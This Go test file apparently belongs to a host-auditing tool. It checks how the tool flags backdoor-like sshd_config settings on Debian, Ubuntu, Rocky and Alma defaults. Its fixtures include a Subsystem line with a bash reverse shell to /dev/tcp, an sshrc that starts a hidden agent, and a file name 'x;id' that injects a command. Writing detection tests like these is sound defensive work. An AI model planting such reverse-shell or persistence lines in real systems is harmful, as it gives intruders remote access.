package sshdconfig

import (
	"io/fs"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/corvus-gateway/spoor/internal/check"
	"github.com/corvus-gateway/spoor/internal/checktest"
)

// loadTree copies testdata/<name> into a fake root.
func loadTree(t *testing.T, fsys *checktest.FS, name string) {
	t.Helper()
	base := filepath.Join("testdata", name)
	err := filepath.WalkDir(base, func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(base, p)
		fsys.File("/"+filepath.ToSlash(rel), string(b), 0o644)
		return nil
	})
	if err != nil {
		t.Fatal(err)
	}
}

const lockedRoot = "root:x:0:0:root:/root:/bin/bash\n"
const lockedShadow = "root:*:19820:0:99999:7:::\n"

// distro builds a fake root with the distribution's real default sshd
// configuration and package ownership as found in the official images.
func distro(t *testing.T, name string) *checktest.FS {
	fsys := checktest.NewFS(t)
	loadTree(t, fsys, name)
	fsys.File("/etc/passwd", lockedRoot, 0o644)
	fsys.File("/etc/shadow", lockedShadow, 0o640)
	switch name {
	case "rocky9", "alma9":
		fsys.Owned("/etc/ssh/sshd_config", "openssh-server", "")
		fsys.Owned("/etc/ssh/sshd_config.d/50-redhat.conf", "openssh-server", "")
	}
	return fsys
}

func TestDistroDefaults(t *testing.T) {
	for _, d := range []string{"debian12", "ubuntu2404", "rocky9", "alma9"} {
		t.Run(d, func(t *testing.T) {
			got := checktest.Run(t, Check{}, distro(t, d).Context())
			checktest.None(t, got, check.Review)
			p := checktest.Want(t, got, check.Info, "ports")
			if p.Evidence["ports"] != "22" {
				t.Errorf("ports = %q", p.Evidence["ports"])
			}
			checktest.NoneAbout(t, got, check.Info, "crypto-policies")
			checktest.NoneAbout(t, got, check.Info, "50-redhat.conf")
		})
	}
	// AlmaLinux ships PermitRootLogin yes in an unowned drop-in; root has
	// no password there, so this is only listed.
	got := checktest.Run(t, Check{}, distro(t, "alma9").Context())
	checktest.Want(t, got, check.Info, "permitrootlogin")
	checktest.Want(t, got, check.Info, "file:/etc/ssh/sshd_config.d/25-permitrootlogin.conf")
	// Ubuntu cloud images: cloud-init's drop-in is listed.
	got = checktest.Run(t, Check{}, distro(t, "ubuntu2404").Context())
	checktest.Want(t, got, check.Info, "file:/etc/ssh/sshd_config.d/50-cloud-init.conf")
}

func TestNoSSHServer(t *testing.T) {
	fsys := checktest.NewFS(t)
	ctx := fsys.Context()
	got := checktest.Run(t, Check{}, ctx)
	if len(got) != 0 {
		t.Errorf("got findings without sshd_config:\n%s", checktest.Dump(got))
	}
	if len(ctx.Notes()) == 0 {
		t.Error("want a note")
	}
}

func TestCases(t *testing.T) {
	const base = "Include /etc/ssh/sshd_config.d/*.conf\nUsePAM yes\n"
	cases := []struct {
		name    string
		main    string            // sshd_config content (base prepended)
		extra   map[string]string // other files
		shadow  string            // root's shadow line ("" = locked)
		noPkgDB bool
		sev     check.Severity
		about   string
		none    bool
	}{
		{name: "empty passwords", main: "PermitEmptyPasswords yes\n", sev: check.Suspicious, about: "permitemptypasswords"},
		{name: "empty passwords in drop-in", extra: map[string]string{"/etc/ssh/sshd_config.d/10-x.conf": "PermitEmptyPasswords=yes\n"}, sev: check.Suspicious, about: "permitemptypasswords"},
		{name: "empty passwords no", main: "PermitEmptyPasswords no\n", about: "permitemptypasswords", none: true},
		{name: "first value wins", extra: map[string]string{"/etc/ssh/sshd_config.d/10-x.conf": "PermitEmptyPasswords no\n"}, main: "PermitEmptyPasswords yes\n", about: "permitemptypasswords", none: true},
		{name: "empty passwords in match", main: "Match User guest\n  PermitEmptyPasswords yes\n", sev: check.Suspicious, about: "permitemptypasswords@match:User guest"},
		{name: "akf default", main: "AuthorizedKeysFile .ssh/authorized_keys .ssh/authorized_keys2\n", about: "authorizedkeysfile", none: true},
		{name: "akf central", main: "AuthorizedKeysFile /etc/ssh/authorized_keys/%u .ssh/authorized_keys\n", sev: check.Review, about: "authorizedkeysfile"},
		{name: "akf tmp", main: "AuthorizedKeysFile .ssh/authorized_keys /tmp/.k\n", sev: check.Suspicious, about: "authorizedkeysfile"},
		{name: "akf dev shm", main: "AuthorizedKeysFile /dev/shm/%u\n", sev: check.Suspicious, about: "authorizedkeysfile"},
		{name: "akf hidden", main: "AuthorizedKeysFile .ssh/authorized_keys .config/.k\n", sev: check.Suspicious, about: "authorizedkeysfile"},
		{name: "akf world writable", main: "AuthorizedKeysFile /srv/keys/%u\n", extra: map[string]string{"/srv/keys/.keep": ""}, sev: check.Suspicious, about: "authorizedkeysfile"},
		{name: "akf in match", main: "Match Group sftp\n AuthorizedKeysFile /srv/sftp/%u.keys\n", sev: check.Review, about: "authorizedkeysfile@match:Group sftp"},
		{name: "akc owned", main: "AuthorizedKeysCommand /usr/bin/sss_ssh_authorizedkeys\nAuthorizedKeysCommandUser nobody\n", extra: map[string]string{"/usr/bin/sss_ssh_authorizedkeys": "#!bin"}, sev: check.Review, about: "authorizedkeyscommand"},
		{name: "akc tmp", main: "AuthorizedKeysCommand /tmp/k.sh %u\n", sev: check.Suspicious, about: "authorizedkeyscommand"},
		{name: "akc unowned system path", main: "AuthorizedKeysCommand /usr/bin/keyz\n", extra: map[string]string{"/usr/bin/keyz": "#!bin"}, sev: check.Suspicious, about: "authorizedkeyscommand"},
		{name: "akc unowned local", main: "AuthorizedKeysCommand /usr/local/bin/vault-keys %u\n", extra: map[string]string{"/usr/local/bin/vault-keys": "#!bin"}, sev: check.Review, about: "authorizedkeyscommand"},
		{name: "akc unowned without pkgdb", noPkgDB: true, main: "AuthorizedKeysCommand /usr/bin/keyz\n", extra: map[string]string{"/usr/bin/keyz": "#!bin"}, sev: check.Review, about: "authorizedkeyscommand"},
		{name: "akc none", main: "AuthorizedKeysCommand none\n", about: "authorizedkeyscommand", none: true},
		{name: "apc", main: "AuthorizedPrincipalsCommand /usr/local/bin/principals %u\n", sev: check.Review, about: "authorizedprincipalscommand"},
		{name: "include outside", main: "Include /opt/x/ssh.conf\n", extra: map[string]string{"/opt/x/ssh.conf": "Port 2222\n"}, sev: check.Review, about: "include:/opt/x/ssh.conf"},
		{name: "include relative", main: "Include extra.conf\n", extra: map[string]string{"/etc/ssh/extra.conf": "PermitEmptyPasswords yes\n"}, sev: check.Suspicious, about: "permitemptypasswords"},
		{name: "root login password", main: "PermitRootLogin yes\n", shadow: "root:$6$x$HASH:1:0:99999:7:::\n", sev: check.Review, about: "permitrootlogin"},
		{name: "root login no password auth", main: "PermitRootLogin yes\nPasswordAuthentication no\nKbdInteractiveAuthentication no\n", shadow: "root:$6$x$HASH:1:0:99999:7:::\n", sev: check.Info, about: "permitrootlogin"},
		// Keyboard-interactive through PAM asks for the same password.
		{name: "root login password via PAM keyboard-interactive", main: "PermitRootLogin yes\nPasswordAuthentication no\n", shadow: "root:$6$x$HASH:1:0:99999:7:::\n", sev: check.Review, about: "permitrootlogin"},
		{name: "root login with publickey required", main: "PermitRootLogin yes\nAuthenticationMethods publickey publickey,password\n", shadow: "root:$6$x$HASH:1:0:99999:7:::\n", sev: check.Info, about: "permitrootlogin"},
		{name: "include in tmp", main: "Include /tmp/.s/x.conf\n", extra: map[string]string{"/tmp/.s/x.conf": "Port 22\n"}, sev: check.Suspicious, about: "include:/tmp/.s/x.conf"},
		{name: "hidden include in /etc/ssh", main: "Include /etc/ssh/.hidden\n", extra: map[string]string{"/etc/ssh/.hidden": "Port 22\n"}, sev: check.Suspicious, about: "include:/etc/ssh/.hidden"},
		{name: "trusted CA", main: "TrustedUserCAKeys /etc/ssh/user_ca.pub\n", sev: check.Review, about: "trustedusercakeys"},
		{name: "trusted CA in tmp", main: "TrustedUserCAKeys /var/tmp/ca.pub\n", sev: check.Suspicious, about: "trustedusercakeys"},
		{name: "force command from tmp", main: "Match User backup\n  ForceCommand /dev/shm/.b/run\n", sev: check.Suspicious, about: "forcecommand@match:User backup"},
		{name: "subsystem reverse shell", main: "Subsystem sftp /bin/bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'\n", sev: check.Suspicious, about: "subsystem"},
		{name: "normal subsystem and force command", main: "Subsystem sftp /usr/lib/openssh/sftp-server\nMatch Group sftp\n  ForceCommand internal-sftp\n", about: "subsystem", none: true},
		{name: "sshrc", extra: map[string]string{"/etc/ssh/sshrc": "if read proto cookie; then echo add $proto $cookie | xauth -q -; fi\n"}, sev: check.Review, about: "sshrc"},
		{name: "sshrc payload", extra: map[string]string{"/etc/ssh/sshrc": "nohup /var/tmp/.x/agent >/dev/null 2>&1 &\n"}, sev: check.Suspicious, about: "sshrc"},
		{name: "root login locked root", main: "PermitRootLogin yes\n", sev: check.Info, about: "permitrootlogin"},
		{name: "root login prohibit-password", main: "PermitRootLogin prohibit-password\n", about: "permitrootlogin", none: true},
		{name: "user environment", main: "PermitUserEnvironment yes\n", sev: check.Review, about: "permituserenvironment"},
		{name: "port listing", main: "Port 22\nPort 2222\nListenAddress 10.0.0.1:2200\n", sev: check.Info, about: "ports"},
		{name: "unowned drop-in", extra: map[string]string{"/etc/ssh/sshd_config.d/99-x.conf": "X11Forwarding no\n"}, sev: check.Info, about: "file:/etc/ssh/sshd_config.d/99-x.conf"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			fsys := checktest.NewFS(t)
			fsys.File(MainConfig, base+tc.main, 0o644)
			fsys.Mkdir("/etc/ssh/sshd_config.d")
			fsys.File("/etc/passwd", lockedRoot, 0o644)
			sh := tc.shadow
			if sh == "" {
				sh = lockedShadow
			}
			fsys.File("/etc/shadow", sh, 0o640)
			for p, c := range tc.extra {
				fsys.File(p, c, 0o644)
			}
			if tc.name == "akf world writable" {
				if err := os.Chmod(fsys.Host("/srv/keys"), 0o777); err != nil {
					t.Fatal(err)
				}
			}
			if tc.name == "akc owned" {
				fsys.Owned("/usr/bin/sss_ssh_authorizedkeys", "sssd-common", "")
			}
			if tc.noPkgDB {
				fsys.NoPackageDB()
			}
			got := checktest.Run(t, Check{}, fsys.Context())
			if tc.none {
				checktest.NoneAbout(t, got, check.Info, tc.about)
				return
			}
			f := checktest.Want(t, got, tc.sev, tc.about)
			if f.Severity > check.Info && (f.Verify == "" || f.Benign == "") {
				t.Errorf("finding lacks verify/benign: %+v", f)
			}
		})
	}
}

func TestPortsEvidence(t *testing.T) {
	fsys := checktest.NewFS(t)
	fsys.File(MainConfig, "Port 2222\nPort 22\nListenAddress [::1]:2200\nListenAddress 0.0.0.0\n", 0o644)
	got := checktest.Run(t, Check{}, fsys.Context())
	f := checktest.Want(t, got, check.Info, "ports")
	if f.Evidence["ports"] != "22, 2200, 2222" {
		t.Errorf("ports = %q", f.Evidence["ports"])
	}
}

func TestPermissions(t *testing.T) {
	fsys := checktest.NewFS(t)
	fsys.File(MainConfig, "Include /etc/ssh/sshd_config.d/*.conf\n", 0o644)
	fsys.File("/etc/ssh/sshd_config.d/10-x.conf", "Port 22\n", 0o666)
	got := checktest.Run(t, Check{}, fsys.Context())
	checktest.Want(t, got, check.Suspicious, "perm:/etc/ssh/sshd_config.d/10-x.conf")
	if n := len(checktest.Find(got, "perm:")); n != 1 {
		t.Errorf("want only the drop-in flagged, got %d perm findings", n)
	}
}

func TestParse(t *testing.T) {
	c := Parse(nil, "x", "# comment\n"+
		"  Port=2222 # trailing\n"+
		"AuthorizedKeysFile \".ssh/my keys\" .ssh/authorized_keys\n"+
		"ChallengeResponseAuthentication no\n"+
		"Match User bob Address 10.0.0.0/8\n"+
		"  PasswordAuthentication yes\n"+
		"Match all\n"+
		"X11Forwarding no\n")
	d, ok := c.Global("port")
	if !ok || !reflect.DeepEqual(d.Args, []string{"2222"}) {
		t.Errorf("port = %+v", d)
	}
	if got := c.AuthorizedKeysFiles(); !reflect.DeepEqual(got, []string{".ssh/my keys", ".ssh/authorized_keys"}) {
		t.Errorf("akf = %q", got)
	}
	if _, ok := c.Global("kbdinteractiveauthentication"); !ok {
		t.Error("alias not mapped")
	}
	if _, ok := c.Global("passwordauthentication"); ok {
		t.Error("match option treated as global")
	}
	pa := c.All("passwordauthentication")
	if len(pa) != 1 || pa[0].Match != "User bob Address 10.0.0.0/8" {
		t.Errorf("match = %+v", pa)
	}
	if _, ok := c.Global("x11forwarding"); !ok {
		t.Error("Match all did not end the block")
	}
	if got := (*Config)(nil).AuthorizedKeysFiles(); !reflect.DeepEqual(got, DefaultAuthorizedKeysFiles) {
		t.Errorf("nil config akf = %q", got)
	}
}

func TestIncludeLoopAndDepth(t *testing.T) {
	fsys := checktest.NewFS(t)
	fsys.File(MainConfig, "Include a.conf\n", 0o644)
	fsys.File("/etc/ssh/a.conf", "Include b.conf\nPort 1\n", 0o644)
	fsys.File("/etc/ssh/b.conf", "Include a.conf\nInclude /etc/ssh/sshd_config\n", 0o644)
	c := Load(fsys.Context().Root)
	if len(c.Files) != 3 || len(c.Problems) == 0 {
		t.Errorf("files=%v problems=%v", c.Files, c.Problems)
	}
}

func TestMatchEndsWithIncludedFile(t *testing.T) {
	fsys := checktest.NewFS(t)
	fsys.File(MainConfig, "Include a.conf\nPermitRootLogin no\n", 0o644)
	fsys.File("/etc/ssh/a.conf", "Match User x\n  Port 3\n", 0o644)
	c := Load(fsys.Context().Root)
	d, ok := c.Global("permitrootlogin")
	if !ok || d.Match != "" {
		t.Errorf("Match leaked out of included file: %+v", d)
	}
}

func TestExpandTokens(t *testing.T) {
	cases := []struct{ in, want string }{
		{".ssh/authorized_keys", "/home/bob/.ssh/authorized_keys"},
		{"%h/.ssh/k", "/home/bob/.ssh/k"},
		{"/etc/ssh/keys/%u", "/etc/ssh/keys/bob"},
		{"/etc/ssh/keys/%U.%%", "/etc/ssh/keys/1001.%"},
		{"/x/%z", "/x/%z"},
	}
	for _, c := range cases {
		if got := ExpandTokens(c.in, "/home/bob", "bob", "1001"); got != c.want {
			t.Errorf("%s -> %s, want %s", c.in, got, c.want)
		}
	}
}

func TestSplitArgs(t *testing.T) {
	got := SplitArgs(`a "b c" 'd\'e' f\ g #h`)
	want := []string{"a", "b c", "d'e", "f g"}
	if !reflect.DeepEqual(got, want) {
		t.Errorf("%q", got)
	}
	if strings.Join(SplitArgs(""), "") != "" {
		t.Error("empty")
	}
}

// TestTooLarge makes sure a padded configuration file is reported instead
// of being skipped silently (sshd reads files of any size).
func TestTooLarge(t *testing.T) {
	fsys := checktest.NewFS(t)
	fsys.File(MainConfig, "Include /etc/ssh/sshd_config.d/*.conf\n", 0o644)
	pad := strings.Repeat("# padding padding padding padding padding padding\n", (maxFileBytes/50)+10)
	fsys.File("/etc/ssh/sshd_config.d/00-big.conf", pad+"PermitEmptyPasswords yes\n", 0o644)
	got := checktest.Run(t, Check{}, fsys.Context())
	checktest.Want(t, got, check.Suspicious, "too-large:/etc/ssh/sshd_config.d/00-big.conf")
}

// TestVerifyQuoting makes sure a file name chosen by an intruder cannot run
// as a command when a person pastes the Verify line.
func TestVerifyQuoting(t *testing.T) {
	fsys := checktest.NewFS(t)
	fsys.File(MainConfig, "Include /etc/ssh/sshd_config.d/*\n", 0o644)
	fsys.File("/etc/ssh/sshd_config.d/x;id", "PermitEmptyPasswords yes\n", 0o644)
	got := checktest.Run(t, Check{}, fsys.Context())
	f := checktest.Want(t, got, check.Suspicious, "permitemptypasswords")
	if !strings.Contains(f.Verify, "'/etc/ssh/sshd_config.d/x;id'") {
		t.Errorf("verify not quoted: %s", f.Verify)
	}
}

func FuzzParse(f *testing.F) {
	for _, d := range []string{"debian12", "rocky9"} {
		b, err := os.ReadFile(filepath.Join("testdata", d, "etc/ssh/sshd_config"))
		if err != nil {
			f.Fatal(err)
		}
		f.Add(string(b))
	}
	f.Add("Match User x\n PermitRootLogin yes\nAuthorizedKeysFile \"a b\" 'c\\'d' %h/%u/%%\nInclude =x\n")
	f.Fuzz(func(t *testing.T, text string) {
		c := Parse(nil, "x", text)
		for _, d := range c.Directives {
			if d.Keyword == "" {
				t.Fatal("empty keyword")
			}
		}
		for _, p := range c.AuthorizedKeysFiles() {
			ExpandTokens(p, "/home/u", "u", "1000")
		}
		passwordLogin(c)
	})
}
